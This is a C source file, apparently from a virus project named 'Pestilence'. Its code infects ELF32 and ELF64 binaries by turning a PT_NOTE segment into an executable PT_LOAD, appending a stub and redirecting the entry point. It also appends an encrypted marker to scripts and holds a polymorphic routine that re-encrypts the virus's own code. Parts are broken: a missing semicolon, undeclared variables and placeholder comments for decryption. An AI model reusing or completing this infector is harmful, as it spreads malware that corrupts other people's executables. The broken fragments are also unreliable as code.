#include <ft_pestilence.h>
#include "stub_code64.h"
#include "stub_code32.h"
/* ------------------------------------------------------------------------- */
/* Class-specific stages: they read/write the real Elf32 / Elf64 structs     */
/* from binary->buffer (or p->target_file) and store results in the shared   */
/*  t_pestilence.                                                                */
/* These are the only functions that must exist in a 32- and a 64-bit form.  */
/* ------------------------------------------------------------------------- */

// Redirect the entry point to the stub and turn the hijacked PT_NOTE into the
// stub's PT_LOAD.
static void patch_elf64(t_pestilence *p)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->target_file;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->target_file + eh->e_phoff);

    eh->e_entry    = p->payload_va;

    Elf64_Phdr *ptnote = &ph[p->ptnote_pos];
    ptnote->p_type   = PT_LOAD;
    ptnote->p_offset = p->payload_offset;
    ptnote->p_vaddr  = p->payload_va;
    ptnote->p_paddr  = p->payload_va;
    ptnote->p_filesz = p->payload_size;
    ptnote->p_memsz  = p->payload_size;
    ptnote->p_flags  = PF_R | PF_W | PF_X;
    ptnote->p_align  = PAGE;
}

static void patch_elf32(t_pestilence *p)
{
    Elf32_Ehdr *eh = (Elf32_Ehdr *)p->target_file;
    Elf32_Phdr *ph = (Elf32_Phdr *)(p->target_file + eh->e_phoff);

    eh->e_entry    = p->payload_va;

    Elf32_Phdr *ptnote = &ph[p->ptnote_pos];
    ptnote->p_type   = PT_LOAD;
    ptnote->p_offset = p->payload_offset;
    ptnote->p_vaddr  = p->payload_va;
    ptnote->p_paddr  = p->payload_va;
    ptnote->p_filesz = p->payload_size;
    ptnote->p_memsz  = p->payload_size;
    ptnote->p_flags  = PF_R | PF_W | PF_X;
    ptnote->p_align  = PAGE;
}

/* ------------------------------------------------------------------------- */
/* Class-independent stages: they only touch scalars and raw bytes, so a     */
/* single version serves both ELF32 and ELF64.                               */
/* ------------------------------------------------------------------------- */

// Build the output image: copy the original binary unchanged, then append the
// stub at the PAGE-aligned end of the image.
static bool assemble_output(t_pestilence *p)
{
    size_t image_size = (size_t)p->binary->file_size;

    p->payload_offset = (image_size + PAGE - 1) & ~(PAGE - 1);
    p->target_size    = p->payload_offset + p->payload_size;
    p->target_file    = ft_calloc(1, p->target_size);
    if(!p->target_file)
    {
        return false;
    }
    // Original image, unchanged
    ft_memcpy(p->target_file, p->binary->buffer, image_size);
    // Stub at the PAGE-aligned end
    ft_memcpy(p->target_file + p->payload_offset, p->payload, p->payload_size);
    return true;
}

// Write the new binary in one shot
static bool write_output(t_pestilence *p, const char *path)
{
    long fd = syscall(SYS_openat, AT_FDCWD, path, O_WRONLY | O_TRUNC, 0755);
    if(fd == -1)
    {
        return false;
    }
    if(write(fd, p->target_file, p->target_size) != (ssize_t)p->target_size)
    {
        syscall(SYS_close, fd);
        return false;
    }
    syscall(SYS_close, fd);
    return true;
}

static bool get_marker_offset(const unsigned char *buffer, const size_t limit, const uint32_t marker, size_t *offset)
{
    bool found = false;
    for(size_t k = 0; k + 16 <= limit; k++)
    {
        bool match = true;
        for(int i = 0; i < 4; i++)
        {
            if(*(uint32_t *)(buffer + k + 4 * i) != marker)
            {
                match = false;
                break;
            }
        }
        if(match)
        {
            *offset = k;
            found = true;
            break;
        }
    }
    return found;
}

static t_derived_key *recover_key(t_pestilence *p)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->binary->buffer;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->binary->buffer + eh->e_phoff);

    off_t stub_off = -1;
    for (int i = 0; i < eh->e_phnum; i++) {
        if (ph[i].p_type == PT_LOAD && ph[i].p_vaddr == eh->e_entry) {
            stub_off = ph[i].p_offset;
            break;
        }
    }
    if (stub_off < 0)
        return NULL;

    size_t key_off
    size_t iv_off;
    if (!get_marker_offset(stub_code64, stub_code_len64, KEY_MKR, &key_off))
        return NULL;
    if (!get_marker_offset(stub_code64, stub_code_len64, IV_MKR,  &iv_off))
        return NULL;

    t_derived_key *DK = malloc(sizeof(*DK));
    if (!DK)
        return NULL;
    DK->key = malloc(16);
    DK->iv  = malloc(16);
    if (!DK->key || !DK->iv)
    {
        free(DK->key);
        free(DK->iv);
        free(DK);
        return NULL;
    }
    ft_memcpy(DK->key, p->binary->buffer + stub_off + key_off, 16);
    ft_memcpy(DK->iv,  p->binary->buffer + stub_off + iv_off,  16);

    return DK;
}
/* ------------------------------------------------------------------------- */
/* Pipelines                                                                 */
/* ------------------------------------------------------------------------- */

// Pipeline: hijack a PT_NOTE, drop the stub past the image, redirect the entry.
int infects_64(t_binary *binary, char *full_path)
{
    t_pestilence p = {0};
    p.binary = binary;
    if(!elf64_parser(&p))
        return free_packer(&p, 1);
    if(!build_stub(&p, stub_code64, stub_code_len64))
        return free_packer(&p, 1);
    if(!assemble_output(&p))
        return free_packer(&p, 1);
    patch_elf64(&p);
    if(!write_output(&p, full_path))
        return free_packer(&p, 1);
    return free_packer(&p, 0);
}

int infects_32(t_binary *binary, char *full_path)
{
    t_pestilence p = {0};
    p.binary = binary;
    if(!elf32_parser(&p))
        return free_packer(&p, 1);
    if(!build_stub(&p, stub_code32, stub_code_len32))
        return free_packer(&p, 1);
    if(!assemble_output(&p))
        return free_packer(&p, 1);
    patch_elf32(&p);
    if(!write_output(&p, full_path))
        return free_packer(&p, 1);
    return free_packer(&p, 0);
}

int infects_script(t_binary *binary, char *full_path)
{
    t_pestilence p      = {0};
    p.binary        = binary;
    p.target_size   = p.binary->file_size + strlen(PESTILENCE) + 2;
    p.target_file   = ft_calloc(1, p.target_size);
    
    if(!p.target_file)
        return(free_packer(&p, 1));
    ft_memcpy(p.target_file, p.binary->buffer, p.binary->file_size);
    ft_memcpy(p.target_file + p.binary->file_size, "\n#", 2);
    char *str = str_decrypt(PESTILENCE);
    if(!str)
        return free_packer(&p, 1);
    ft_memcpy(p.target_file + p.binary->file_size + 2, str, strlen(PESTILENCE));
    free(str);
    if(!write_output(&p, full_path))
        return free_packer(&p, 1);
    return free_packer(&p, 0);
}

int polymorphy(void)
{
    char *pestilence = "./Pestilence";

    t_binary *binary = ft_calloc(1, sizeof(t_binary));
    if(!binary)
        return 1;
    open_binary_in_memory(pestilence, binary);
    if(!binary->buffer)
        return 1;

    t_pestilence p = {0};
    p.binary = binary;
    if(!elf64_parser(&p))
        return free_packer(&p, 1);
    t_derived_key* DK = recover_key(&p);
    if (key != NULL)
    {
        // decrypt text
        // decompress text
        free(Dk->key);
        free(Dk->iv);
        free(Dk);
    }
    if(!compress_text64(&p))
        return free_packer(&p, 1);
    p.DK = genkey();
    encrypt(p.blob, p.blob_size, p.DK.key, p.DK.iv);
    if(!build_stub(&p, stub_code64, stub_code_len64))
        return free_packer(&p, 1);
    if(!assemble_output(&p))
        return free_packer(&p, 1);
    patch_elf64(&p);

    if(!write_output(&p, pestilence))
        return free_packer(&p, 1);
    free_binary(binary);
    return free_packer(&p, 0);
}